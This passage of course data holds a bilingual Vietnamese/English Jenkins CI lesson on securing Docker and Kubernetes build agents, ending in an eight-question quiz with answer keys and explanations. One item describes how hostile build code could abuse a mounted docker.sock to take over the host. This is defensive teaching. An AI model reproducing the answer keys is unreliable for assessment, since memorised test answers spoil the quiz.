</ol><p><strong>Đạt khi:</strong> bước 1 ra <code>Tổng: 9/10</code> (mất tiêu chí 6); bước 2 ra <code>Tổng: 8/10</code> và bản đồ cho thấy người lạ chọn được <code>agent-deploy</code>; bước 3 bản đồ báo TREO ở lượt <code>main</code> và điểm là <code>9/10</code>. Bước 4 (nếu làm): lệnh thứ hai báo không thấy tệp rồi in <code>sach</code>, lệnh thứ tư in <code>dau-vet</code>.</p></div>
<p>Ba bước đầu đã thử trên máy soạn. Bước 4 chưa chạy trong bài (máy soạn không dùng Docker); điều cần thấy ghi ở "Đạt khi".</p>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">Executor (chỗ chạy việc)</span><span class="v">Mỗi executor chạy một việc; hết chỗ thì việc phải chờ.</span></div><div class="kv"><span class="k">Label (nhãn máy)</span><span class="v">Cách Jenkinsfile chọn máy; không phải quyền.</span></div><div class="kv"><span class="k">Ephemeral agent (máy dùng một lần)</span><span class="v">Tạo cho một build rồi xoá.</span></div><div class="kv"><span class="k">Trust (mức tin cậy PR)</span><span class="v">Chọn PR từ fork được dùng Jenkinsfile của ai.</span></div><div class="kv"><span class="k">docker.sock (cửa ra lệnh cho Docker)</span><span class="v">Gắn vào build là trao quyền rất lớn trên máy.</span></div><div class="kv"><span class="k">Pod template (mẫu pod)</span><span class="v">Mô tả pod mà Jenkins tạo cho một build.</span></div><div class="kv"><span class="k">Rubric (bảng tiêu chí chấm)</span><span class="v">Danh sách tiêu chí kèm điểm; ở đây là một chương trình.</span></div></div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Câu hỏi đầu tiên cho mỗi stage là: máy nào, cờ gì, trên máy đó có gì đáng lấy.</li>
<li>Giữ một executor ở đầu rồi xin thêm có thể đẩy việc lên controller hoặc làm pipeline treo.</li>
<li>PR không cần chạm Jenkinsfile: script và Dockerfile trong repo đã là mã của nó.</li>
<li>Container mới chưa phải máy mới; volume và máy chủ còn đó.</li>
<li>Label và <code>when</code> chọn đường đi; quyền phải được đặt ngoài tệp mà người đóng góp sửa được.</li>
<li>Điểm 10/10 của một bộ chấm chỉ nói về đúng những gì nó kiểm.</li>
</ul>

<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">agent, reuseNode, when, beforeAgent và các tuỳ chọn của agent dockerfile.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/docker/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using Docker with Pipeline</span><span class="lc-sub">Pipeline chạy các bước trong container thế nào.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Vì sao không build trên built-in node.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/kubernetes/" target="_blank" rel="noopener">
  <span class="lc-ico">☸</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Kubernetes plugin</span><span class="lc-sub">Pod template, các container và tuỳ chọn.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Docker — Engine security</span><span class="lc-sub">Vì sao quyền điều khiển daemon là quyền rất lớn.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🔓</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — tj-actions/changed-files</span><span class="lc-sub">Thông báo chính thức về CVE-2025-30066.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.5 — Chapter 3 quiz|||3.5 — Kiểm tra Chương 3",
      slug: "jgc-3-5-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống về agent Docker và Kubernetes: công cụ trong ảnh, quyền cache, docker.sock, mạng trong pod, quota, PR từ fork, volume dùng chung và executor.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Quiz 3.5 · Docker and Kubernetes agents</span>
<h2>For every build, know which machine runs it, what it can reach there and what it leaves behind</h2>
<p class="lead">Eight situations from the four items of Chapter 3, in lesson order. They are the kind an intern can meet in the first week: a tool that "is installed" but not found, a build that waits forever, a pull request from a stranger.</p>
<div class="callout ok"><p>You have 12 minutes. Aim for 7 out of 8. Answer before reopening the lessons. Then read every explanation, including those for questions you got right, because each one says why a tempting option is wrong.</p></div>
<h3>Self-check before you start</h3>
<ul>
<li>I can say which tools and files a step inside <code>agent { docker }</code> sees, and what <code>reuseNode</code> (reuse the same node and workspace) changes.</li>
<li>I can explain why a cache volume (storage managed by Docker) can raise <code>EACCES</code> (permission denied), and why <code>docker.sock</code> (the door for ordering Docker around) is so powerful.</li>
<li>I can read a pod template: which containers share a network, and what requests, limits and a quota (namespace ceiling) each do.</li>
<li>I can say why the controller (the machine that coordinates Jenkins) should have 0 executors (build slots), and what else protects it.</li>
<li>I can say what the Trust setting and a label (machine tag) decide, and what they do not decide.</li>
<li>I can explain what a disposable agent removes, why outbound network must be blocked at network level, and where a deploy credential (a secret Jenkins stores) must live.</li>
</ul>
<h3>Review the thread of the chapter</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">3.1</span><span class="lz-t">Docker agents</span><span class="lz-d">What the build runs in and what survives it. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">Lesson 3.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">3.2</span><span class="lz-t">Kubernetes agents</span><span class="lz-d">One pod (group of containers) per build, described by a template. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">Lesson 3.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">3.3</span><span class="lz-t">Agent security</span><span class="lz-d">Whose code reaches which machine, and where it can send data. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">Lesson 3.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">3.4</span><span class="lz-t">Lab and milestone</span><span class="lz-d">Take over a fleet of build machines, sort the builds, then grade it. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-4-lab">Lab 3</a>.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "it runs in a container, so it is isolated".</strong> This is the idea most likely to cost points here. A container gives a fresh set of tools. It does not choose the machine, it does not empty the volumes, and it does not stop network calls. With <code>docker.sock</code> or privileged mode it can reach the machine itself. For each situation ask: which machine, which flags, what is there worth taking, and what survives the build.</p></div>
<p>Interview starting points for an intern: "<code>agent { label }</code> or <code>agent { docker }</code>?", "why not build on the controller?", "the agent is online but the build is queued, what do you check?". Practise answering each aloud in two sentences: what happens, then why.</p>
<p>cuongthai.com does not need Jenkins agents today: images are built on a home machine, the VPS (rented virtual server) only pulls and swaps them, and one person deploys. One habit still applies: a test or trial environment should not hold real production keys. Several groups of build machines become worth it when outsiders send pull requests or many teams share the build system.</p>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">Look up agent, docker, dockerfile, reuseNode, none and when after the quiz.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Securing Jenkins</span><span class="lc-sub">The official security section: controller isolation, access control and which account's permissions a build runs with (Access Control for Builds).</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Kiểm tra 3.5 · Agent Docker và Kubernetes</span>
<h2>Với mỗi build, phải biết nó chạy ở máy nào, với tới được gì ở đó và để lại gì</h2>
<p class="lead">Tám tình huống từ bốn bài của Chương 3, theo thứ tự bài. Đây là kiểu chuyện intern (thực tập sinh) có thể gặp ngay tuần đầu: công cụ "cài rồi mà" vẫn báo không thấy, build chờ mãi, một pull request (đề nghị gộp mã) từ người lạ.</p>
<div class="callout ok"><p>Bạn có 12 phút. Hãy nhắm 7/8. Trả lời trước, chưa mở lại bài. Sau đó đọc hết phần giải thích, kể cả câu đã làm đúng, vì mỗi lời giải thích đều nói vì sao một phương án hấp dẫn lại sai.</p></div>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi nói được một bước bên trong <code>agent { docker }</code> thấy công cụ và tệp nào, và <code>reuseNode</code> (dùng lại node và workspace) đổi điều gì.</li>
<li>Tôi giải thích được vì sao volume cache (ổ chứa do Docker quản) gây <code>EACCES</code> (không có quyền), và vì sao <code>docker.sock</code> (cửa ra lệnh cho Docker) mạnh đến thế.</li>
<li>Tôi đọc được pod template (mẫu pod): container nào chung mạng, còn request (mức xin), limit (mức trần) và quota (hạn mức namespace) mỗi thứ làm gì.</li>
<li>Tôi nói được vì sao controller (máy điều phối của Jenkins) nên có 0 executor (suất chạy), và còn gì nữa để giữ nó.</li>
<li>Tôi nói được mục Trust (mức tin cậy) và label (nhãn máy) quyết định điều gì, không quyết định điều gì.</li>
<li>Tôi giải thích được agent dùng một lần xoá được gì, vì sao chiều mạng đi ra phải chặn ở tầng mạng, và credential (bí mật Jenkins cất hộ) để deploy phải đặt ở đâu.</li>
</ul>
<h3>Ôn lại mạch của chương</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">3.1</span><span class="lz-t">Agent Docker</span><span class="lz-d">Build chạy trong cái gì, sau đó còn lại gì. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">Bài 3.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">3.2</span><span class="lz-t">Agent Kubernetes</span><span class="lz-d">Mỗi build một pod (nhóm container), mô tả bằng một mẫu. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">Bài 3.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">3.3</span><span class="lz-t">Bảo mật agent</span><span class="lz-d">Mã của ai tới máy nào, và gửi dữ liệu đi đâu được. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">Bài 3.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">3.4</span><span class="lz-t">Lab và mốc dự án</span><span class="lz-d">Nhận bàn giao một đội máy build, xếp lại từng build rồi chấm điểm. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-4-lab">Lab 3</a>.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "chạy trong container rồi nên đã cô lập".</strong> Đây là ý dễ làm mất điểm nhất ở bài này. Container cho một bộ công cụ mới. Nó không chọn máy, không dọn volume, không chặn được lời gọi mạng. Có <code>docker.sock</code> hoặc chế độ privileged (đặc quyền) thì nó với tới cả máy. Với mỗi tình huống hãy hỏi: máy nào, cờ gì, trên đó có gì đáng lấy, và cái gì còn lại sau build.</p></div>
<p>Câu mở đầu hay dùng để hỏi intern: "<code>agent { label }</code> khác <code>agent { docker }</code> thế nào?", "vì sao không build trên controller?", "agent online mà build nằm ở hàng đợi thì xem gì?". Hãy tập trả lời thành tiếng mỗi câu trong hai ý: chuyện gì xảy ra, rồi vì sao.</p>
<p>cuongthai.com hiện chưa cần agent Jenkins: ảnh được build ở máy nhà, VPS (máy chủ ảo thuê) chỉ kéo về và tráo, và một người deploy. Một thói quen vẫn dùng được ngay: môi trường chạy thử không nên cầm khoá thật của production. Nhiều nhóm máy build đáng dựng khi có người ngoài gửi pull request, hoặc nhiều đội dùng chung hệ thống build.</p>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">Làm xong thì tra lại agent, docker, dockerfile, reuseNode, none và when.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Securing Jenkins</span><span class="lc-sub">Mục bảo mật chính thức: cô lập controller, phân quyền và build chạy với quyền của tài khoản nào (Access Control for Builds).</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "An agent labelled linux has jq (a tool that reads JSON) installed. The pipeline uses agent { docker { image 'node:22-bookworm-slim'; label 'linux' } } and a step runs sh 'jq .version package.json'. The image does not ship jq. What happens?|||Agent mang label (nhãn) linux đã cài jq (công cụ đọc JSON). Pipeline dùng agent { docker { image 'node:22-bookworm-slim'; label 'linux' } } và một bước chạy sh 'jq .version package.json'. Ảnh này không kèm jq. Chuyện gì xảy ra?",
            "options": [
              "It works, because the step borrows jq from the agent that hosts the container|||Chạy được, vì bước đó mượn jq của agent đang chứa container",
              "Jenkins sees jq is missing and moves this one step back to the agent itself|||Jenkins thấy thiếu jq nên tự đưa riêng bước này về chạy trên agent",
              "The step fails with jq not found, because it runs inside the container|||Bước hỏng vì không tìm thấy jq, do nó chạy bên trong container",
              "The build waits in the queue until an agent whose image has jq appears|||Build nằm chờ ở hàng đợi tới khi có agent mà ảnh của nó có jq"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "Every sh step is sent into the build container, so it only sees the tools of the image. The first option is the tempting one: jq really is on the agent, but the workspace goes into the container and the agent's programs do not. Fix it with a Dockerfile for CI that installs jq.|||Mỗi bước sh được gửi vào container build, nên nó chỉ thấy công cụ của ảnh. Phương án đầu dễ chọn nhầm: jq có thật trên agent, nhưng chỉ workspace (thư mục làm việc) đi vào container, còn chương trình của agent thì không. Cách sửa: viết Dockerfile cho CI có cài jq."
          },
          {
            "question": "agent { docker } uses the ready-made image node:22-bookworm-slim with args '-v labflow-npm:/npm-cache' and npm_config_cache = '/npm-cache'. The volume (storage managed by Docker) did not exist before, the image has no /npm-cache folder, and the build runs as uid 1000. npm reports EACCES (permission denied). Which fix is right?|||agent { docker } dùng ảnh có sẵn node:22-bookworm-slim, kèm args '-v labflow-npm:/npm-cache' và npm_config_cache = '/npm-cache'. Volume (ổ chứa do Docker quản) trước đó chưa có, ảnh không có thư mục /npm-cache, còn build chạy bằng uid (số định danh người dùng) 1000. npm báo EACCES (không có quyền). Sửa thế nào là đúng?",
            "options": [
              "Create /npm-cache owned by uid 1000 in a CI Dockerfile, then recreate the volume|||Tạo /npm-cache thuộc uid 1000 trong Dockerfile cho CI, rồi tạo lại volume",
              "Add -u root to args so that npm is allowed to write anywhere in the container|||Thêm -u root vào args để npm được ghi vào mọi chỗ trong container",
              "Run npm install instead of npm ci so that npm stops using that cache folder|||Chạy npm install thay cho npm ci để npm thôi dùng thư mục cache đó",
              "Add retry(3) around the install step so a later attempt gets the permission|||Bọc bước cài bằng retry(3) để lần thử sau sẽ được cấp quyền"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "The new volume belongs to root because the image has nothing at that path, and uid 1000 cannot write there. Create the folder with the right owner in the image and remove the wrongly owned volume. -u root is the tempting shortcut: the red goes away, but root-owned files are left in the workspace and repository code now runs as root.|||Volume mới thuộc root vì ảnh không có gì ở đường dẫn đó, nên uid 1000 không ghi được. Hãy tạo sẵn thư mục đúng chủ trong ảnh, và xoá volume đã tạo sai chủ để nó được tạo lại. -u root là đường tắt hấp dẫn: hết đỏ, nhưng để lại tệp thuộc root trong workspace, và mã trong repo chạy bằng root."
          },
          {
            "question": "On a Linux agent whose Docker daemon (Docker's background service) is the machine's main one, a Jenkinsfile has args '-u root -v /var/run/docker.sock:/var/run/docker.sock'. The image has no docker command. A reviewer asks what hostile test code in this build could do. Best answer?|||Trên một agent Linux dùng Docker daemon (dịch vụ nền của Docker) chính của máy, Jenkinsfile có args '-u root -v /var/run/docker.sock:/var/run/docker.sock'. Ảnh không có lệnh docker. Người review hỏi: mã test độc trong build này làm được gì? Câu trả lời đúng nhất?",
            "options": [
              "Nothing outside the container, since the image does not contain a docker command|||Không làm được gì ngoài container, vì ảnh không có lệnh docker",
              "Only read the list of containers, since a mounted socket file is read-only|||Chỉ đọc được danh sách container, vì tệp socket gắn vào là chỉ đọc",
              "Only damage this workspace, which Jenkins deletes when the build finishes|||Chỉ phá được workspace này, mà Jenkins sẽ xoá khi build xong",
              "Call the daemon through the socket and start a container mounting the host disk|||Gọi daemon qua socket và bật một container gắn ổ đĩa của máy chủ vào"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "docker.sock is the door for giving the daemon orders. The command-line client is only one way to knock: any program can send requests to the socket. So whoever runs code here holds almost the whole machine. The first option is tempting because it confuses the tool with the permission.|||docker.sock là cửa ra lệnh cho daemon. Lệnh docker chỉ là một cách gõ cửa: chương trình nào cũng gửi yêu cầu vào socket (đầu nối nội bộ) được. Vì vậy ai chạy được mã ở đây thì cầm gần cả máy. Phương án đầu dễ chọn vì nhầm công cụ với quyền."
          },
          {
            "question": "A Kubernetes agent pod has two containers, node and redis. Tests run in node with REDIS_URL=redis://redis:6379, copied from the team's Docker Compose file, and cannot find a host named redis. The redis container is running. What do you change?|||Pod (nhóm container chạy cùng nhau) của agent Kubernetes có hai container là node và redis. Test chạy trong node với REDIS_URL=redis://redis:6379, chép từ tệp Docker Compose của đội, và báo không tìm thấy máy tên redis. Container redis vẫn đang chạy. Bạn đổi gì?",
            "options": [
              "Give the redis container command sleep so that its name gets registered|||Đặt lệnh sleep cho container redis để tên của nó được đăng ký",
              "Point the URL at 127.0.0.1:6379, because containers in a pod share one network|||Trỏ URL tới 127.0.0.1:6379, vì các container trong một pod chung một mạng",
              "Move redis into a second pod template so that it receives its own DNS name|||Chuyển redis sang một pod template thứ hai để nó có tên DNS riêng",
              "Wrap the test step in container('redis') so that the name redis resolves|||Bọc bước test trong container('redis') để tên redis được phân giải"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "A pod has one IP address and its containers reach each other on 127.0.0.1. In Compose each service gets a name on the network; a container name inside a pod is not such a host name. Adding sleep is the tempting mix-up: it is for tool containers, and on redis it would stop Redis from starting.|||Cả pod có một địa chỉ IP, các container trong đó gọi nhau qua 127.0.0.1. Ở Compose mỗi dịch vụ có một tên trên mạng; còn tên container trong pod không phải tên máy như vậy. Thêm sleep là chỗ dễ lẫn: nó dành cho container công cụ, đặt cho redis thì Redis không chạy."
          },
          {
            "question": "The agent namespace has a ResourceQuota (total ceiling) of requests.cpu: 3. Each build pod requests 100m for jnlp and 1 CPU for maven. Two builds are running and a third one has been waiting for a long time. The nodes still have plenty of room. What should you expect and check?|||Namespace (ngăn riêng trong cụm) của agent có ResourceQuota (trần tổng) requests.cpu: 3. Mỗi pod build xin 100m cho jnlp và 1 CPU cho maven. Hai build đang chạy, build thứ ba chờ mãi. Các node (máy trong cụm) còn rất rộng. Bạn sẽ thấy gì và kiểm ở đâu?",
            "options": [
              "A third pod in Pending state; read the Events section of describe pod|||Có pod thứ ba ở trạng thái Pending; đọc phần Events của describe pod",
              "A third pod that is OOMKilled; raise the memory limit of the maven container|||Pod thứ ba bị OOMKilled; nâng limit RAM của container maven",
              "No third pod; look for exceeded quota in the Console Output or controller log|||Không có pod thứ ba; tìm exceeded quota trong Console Output hoặc log controller",
              "A third pod running slowly; the CPU is throttled until another build ends|||Pod thứ ba chạy chậm; CPU bị bóp cho tới khi một build khác xong"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "Each pod requests 1.1 CPU, so two use 2.2 and a third would need 3.3, above the quota. The API refuses to create it, so there is no pod to describe. Pending is the tempting answer: that is what you see when the pod exists but no node can take it.|||Mỗi pod xin 1,1 CPU, hai pod dùng 2,2, pod thứ ba sẽ thành 3,3 là vượt trần. API (cửa nhận lệnh của cụm) từ chối tạo, nên không có pod nào để describe. Pending dễ bị chọn nhầm: đó là khi pod đã được tạo nhưng không node nào đủ chỗ."
          },
          {
            "question": "A multibranch job sets Trust for fork pull requests to Nobody. The target branch's Jenkinsfile runs sh './ci/test.sh' on label untrusted. A stranger's PR changes both the Jenkinsfile and ci/test.sh, and a build of it runs. What runs?|||Job multibranch (tự tạo build cho từng nhánh và PR) đặt mức Trust (tin cậy) cho PR từ fork là Nobody. Jenkinsfile của nhánh đích chạy sh './ci/test.sh' trên label untrusted. PR (đề nghị gộp mã) của người lạ sửa cả Jenkinsfile lẫn ci/test.sh, và một build của nó được chạy. Cái gì chạy?",
            "options": [
              "The target branch's Jenkinsfile, which executes the ci/test.sh from the PR|||Jenkinsfile của nhánh đích, và nó thực thi ci/test.sh của PR",
              "The target branch's Jenkinsfile and the target branch's ci/test.sh only|||Jenkinsfile và ci/test.sh đều của nhánh đích, không có gì của PR",
              "The Jenkinsfile of the PR, but inside a sandbox that blocks shell commands|||Jenkinsfile của PR, nhưng trong sandbox chặn mọi lệnh shell",
              "Nothing at all, until an administrator approves the PR inside Jenkins|||Không gì cả, cho tới khi quản trị viên duyệt PR ngay trong Jenkins"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "Trust only chooses whose Jenkinsfile is used. The code being tested is still the PR's code, including its scripts. So the agent must hold no keys, be thrown away afterwards and have restricted outbound network. The second option is tempting because Nobody sounds like a wall around all of the PR.|||Trust chỉ chọn dùng Jenkinsfile của ai. Mã được test vẫn là mã của PR, kể cả các script. Vì vậy agent đó không được giữ khoá, dùng xong bỏ và bị giới hạn mạng đi ra. Phương án thứ hai dễ chọn vì chữ Nobody nghe như bức tường chặn cả PR."
          },
          {
            "question": "PR builds and release builds share one long-lived agent. Both use agent { docker } and mount the volume labflow-tools, from which build scripts execute helper programs. A teammate says: each build gets a fresh container, so a PR cannot affect a release. Your reply?|||Build của PR và build phát hành dùng chung một agent sống lâu. Cả hai dùng agent { docker } và gắn volume labflow-tools; script build chạy các chương trình phụ nằm trong đó. Bạn cùng đội nói: mỗi build một container mới, nên PR không ảnh hưởng được bản phát hành. Bạn đáp sao?",
            "options": [
              "Agreed, because removing the container also removes what it wrote to volumes|||Đúng, vì xoá container là xoá luôn những gì nó ghi vào volume",
              "Agreed, as long as the release build runs npm ci before packaging anything|||Đúng, miễn là build phát hành chạy npm ci trước khi đóng gói",
              "Disagree, but a cleanWs() step at the end of each PR build closes the gap|||Sai, nhưng thêm bước cleanWs() cuối mỗi build PR là bịt được",
              "Disagree: the volume outlives the container, so separate the agents and volumes|||Sai: volume sống lâu hơn container, nên phải tách cả máy lẫn volume"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Only the filesystem inside the container is new. A PR can replace a program on the shared volume, and the release build will later run it. Run PR builds on disposable agents with no shared volume. cleanWs() is tempting, but it cleans the workspace, not volumes, and hostile code runs before any cleanup.|||Chỉ hệ tệp bên trong container là mới. PR có thể thay một chương trình trên volume chung, rồi build phát hành chạy đúng chương trình đó. Hãy cho PR chạy trên agent dùng một lần, không chung volume. cleanWs() nghe hấp dẫn nhưng chỉ dọn workspace, không dọn volume, và mã độc chạy trước bước dọn."
          },
          {
            "question": "A pipeline has agent { label 'linux' } at the top, and its Test stage has its own agent { docker } without reuseNode. agent1 (label linux, 1 executor) is the only other node. After you set the built-in node (the controller as a build machine) to 0 executors, the build hangs. Best fix?|||Pipeline có agent { label 'linux' } ở đầu, và stage Test có agent { docker } riêng, không có reuseNode. Ngoài controller chỉ có agent1 (label linux, 1 executor, tức một suất chạy). Sau khi bạn đặt built-in node (chính controller khi làm nơi chạy build) về 0 executor, build đứng mãi. Sửa thế nào tốt nhất?",
            "options": [
              "Give the built-in node its executors back so the Test stage has a place to run|||Trả lại executor cho built-in để stage Test có chỗ chạy",
              "Use agent none at the top and let each stage request the machine it needs|||Đặt agent none ở đầu và để mỗi stage tự xin đúng máy nó cần",
              "Raise agent1 to many executors so every branch and PR always finds a free one|||Tăng agent1 thật nhiều executor để nhánh và PR nào cũng có chỗ",
              "Add a timeout around the pipeline so the hanging build is cut and tried again|||Bọc timeout quanh pipeline để build treo bị cắt rồi chạy lại"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "The pipeline holds the only executor and then asks for a second one: it blocks itself. With agent none, nothing is held between stages. In exchange, the stages no longer share a workspace: every stage with steps must have an agent, and files needed by a later stage must be passed with stash/unstash or as artifacts. (reuseNode true on the Test stage would also stop the second request, but it keeps both stages on one machine.) Restoring executors on the controller does unblock it, but puts builds next to every secret. Adding executors only postpones the failure: once the number of builds holding an outer slot equals the number of executors, they all wait for a second slot and it hangs again; it also forces many builds, including PR code, to share one machine.|||Pipeline đang giữ suất duy nhất rồi lại xin suất thứ hai: nó tự khoá mình. Với agent none, không suất nào bị giữ giữa các stage. Đổi lại, các stage không còn chung workspace: mỗi stage có steps phải có agent, và tệp cần chuyển sang stage sau phải dùng stash/unstash hoặc artifact. (Thêm reuseNode true cho stage Test cũng hết xin suất thứ hai, nhưng khi đó hai bên buộc ở chung một máy.) Trả executor cho controller thì hết treo, nhưng đưa build tới cạnh mọi bí mật. Tăng executor chỉ hoãn lỗi: khi số build đang giữ suất ngoài bằng số executor, tất cả cùng chờ suất thứ hai và lại treo; ngoài ra nhiều build, kể cả mã của PR, phải ở chung một máy."
          }
        ]
      },
    },
  ],
};
